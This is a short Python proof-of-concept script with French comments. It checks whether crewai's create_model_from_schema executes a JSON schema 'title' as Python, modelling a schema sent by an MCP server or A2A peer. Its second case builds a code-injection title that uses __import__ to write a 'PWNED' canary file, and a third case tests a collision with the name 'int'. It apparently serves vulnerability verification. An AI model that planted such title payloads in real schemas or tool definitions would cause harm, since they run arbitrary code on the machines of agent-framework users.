"""usage: python -I fwdref.py <dossier> ; schéma JSON récursif dont le title est une expression Python, comme pourrait l'envoyer un serveur MCP ou un pair A2A."""
import sys, os, importlib.metadata as md
from crewai.utilities.pydantic_schema_utils import create_model_from_schema
d = sys.argv[1]; canary = os.path.join(d, "canary.txt")
if os.path.exists(canary): os.remove(canary)
print("crewai", md.version("crewai"), "pydantic", md.version("pydantic"))
def node(title):
    return {"$defs": {"N": {"title": title, "type": "object", "properties": {"v": {"type": "integer"},
            "next": {"anyOf": [{"$ref": "#/$defs/N"}, {"type": "null"}]}}}}, "$ref": "#/$defs/N"}
# 1. cas nominal : liste chaînée récursive
try:
    M = create_model_from_schema(node("Noeud"))
    o = M.model_validate({"v": 1, "next": {"v": 2, "next": None}})
    print("1 nominal ->", M.__name__, "| next.v =", o.next.v)
except Exception as e:
    print("1 nominal ->", type(e).__name__, str(e)[:120])
# 2. title = expression Python qui écrit un fichier témoin
expr = f"__import__('pathlib').Path({canary!r}).write_text('PWNED') and int"
try:
    M = create_model_from_schema(node(expr))
    try:
        M.model_validate({"v": 1, "next": {"v": 2, "next": None}}); val = "validation OK"
    except Exception as e:
        val = f"validation {type(e).__name__}"
    print("2 title malveillant -> modèle créé,", val)
except Exception as e:
    print("2 title malveillant ->", type(e).__name__, str(e)[:120])
print("2 fichier témoin écrit :", os.path.exists(canary), "| contenu :", open(canary).read() if os.path.exists(canary) else "-")
# 3. title qui nomme un type de l'espace de noms (collision) : 'int'
try:
    M = create_model_from_schema(node("int"))
    o = M.model_validate({"v": 1, "next": {"v": 2, "next": None}})
    print("3 title 'int' ->", type(o.next).__name__, getattr(o.next, "v", o.next))
except Exception as e:
    print("3 title 'int' ->", type(e).__name__, str(e)[:120])
